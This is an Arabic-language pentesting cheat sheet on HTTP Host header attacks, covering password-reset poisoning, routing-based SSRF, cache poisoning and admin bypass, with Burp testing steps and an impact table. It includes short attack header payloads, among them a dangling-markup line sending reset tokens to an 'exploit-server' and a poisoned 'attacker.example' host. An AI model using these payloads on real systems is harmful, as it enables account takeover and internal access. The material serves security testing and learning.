# هجمات HTTP Host Header — ملاحظة سريعة للبنتستينج

## 🧠 الفكرة الأساسية
التطبيق يثق بترويسة `Host` (أو `X-Forwarded-Host`, `Forwarded`, `:authority`) في بناء روابط حساسة أو توجيه الطلبات أو اتخاذ قرارات أمنية. **مجرد انعكاس القيمة ليس ثغرة** — يجب إثبات أثر أمني.

---

## 🔍 أنواع الهجمات (ماذا تختبر)

**1. Basic Host Injection**
- غيّر `Host` إلى نطاقك. راقب ظهوره في: روابط إعادة تعيين كلمة المرور، Redirects (`Location`)، HTML (`<script src=...>`).

**2. Password Reset Poisoning (Dangling Markup)**
- اطلب إعادة تعيين كلمة مرور. غيّر `Host` إلى Exploit Server. افحص البريد: هل رابط إعادة التعيين يشير إلى خادمك؟
- **حمولة قوية** (إذا كان `Host` يُدرج في HTML دون ترميز):
  ```
  Host: target.com:'<a href="//exploit-server/?
  ```
  → يمدد الرابط غير المغلق ليشمل token إعادة التعيين.

**3. Routing-Based SSRF**
- غيّر `Host` إلى IP داخلي (`192.168.0.1`) أو اسم مضيف داخلي. راقب تغير الاستجابة (محتوى مختلف، ترويسات).

**4. SSRF via Flawed Request Parsing**
- استخدم Absolute-form request target:
  ```
  GET http://internal.example/admin HTTP/1.1
  Host: target.example
  ```
  → اختلاف تفسير التوجيه بين الأمامي والخلفي.

**5. Host Validation Bypass via Connection State**
- في Repeater (Keep-alive): طلب أول بـ `Host` صالح، ثم طلب ثانٍ بـ `Host` داخلي على **نفس الاتصال**. هل يتم تخطي التحقق؟

**6. Web Cache Poisoning via Host**
- أرسل `Host: attacker.example` (و/أو `X-Forwarded-Host`). افحص هل تظهر القيمة في مورد مخزن. أعد الطلب حتى `X-Cache: hit`. ثم اطلب بدون الترويسة المسمومة.

**7. Host Header Authentication Bypass**
- هل التطبيق يمنح صلاحيات إدارية بناءً على `Host` فقط (`Host: admin.example.com`)؟ جرّب `/admin`.

---

## 🧭 خطوات الاختبار في Burp

1. **اجمع الطلبات المهمة**: Login، Forgot Password، Registration، Redirects، Admin panels.
2. **اختبر `Host`**: غيّره إلى نطاقك. راقب Body، Headers، `Location`، روابط البريد.
3. **اختبر الترويسات البديلة** (واحدة في كل مرة): `X-Forwarded-Host`, `X-Forwarded-Server`, `Forwarded: host=...;proto=...`.
4. **اختبر HTTP/2**: `:authority` قد يختلف عن `Host`.
5. **اختبر التوجيه**: غيّر `Host` إلى IP داخلي. راقب تغير الاستجابة.
6. **اختبر Cache**: طلب مسموم عدة مرات → `X-Cache: hit` → طلب بدون ترويسة.
7. **أثبت الأثر**: لا تكتفِ بـ `200 OK`. أثبت سرقة token، وصولًا داخليًا، أو تنفيذ JavaScript.

---

## ⚠️ متى تكون الثغرة حقيقية؟

| النتيجة | الحكم |
| :--- | :--- |
| `Host` غريب → 200 OK | ليس بالضرورة |
| القيمة تظهر في HTML دون أثر | ليست ثغرة |
| `Host` يتحكم في رابط إعادة التعيين | **خطيرة** |
| `Host` يوجه إلى خدمة داخلية | **SSRF** |
| استجابة ملوثة تُخزن وتُقدم لآخرين | **Cache Poisoning** |
| تغيير `Host` يمنح صلاحية إدارية | **تجاوز صلاحيات** |

---

## 💡 ما يجب أن تحتفظ به

**اسأل في كل طلب**:
1. هل يُستخدم `Host` لبناء رابط حساس؟
2. هل يثق بـ `X-Forwarded-*` دون تحقق؟
3. هل الأمامي والخلفي يختلفان في تفسير المضيف؟
4. هل الـ Cache يتجاهل `Host` في مفتاحه؟
5. هل التحقق من `Host` يتم مرة واحدة فقط؟

**القاعدة الذهبية**: لا تبحث عن "استجابة مختلفة عند تغيير `Host`". ابحث عن **قرار أمني أو رابط حساس** يعتمد على قيمة يتحكم بها المهاجم.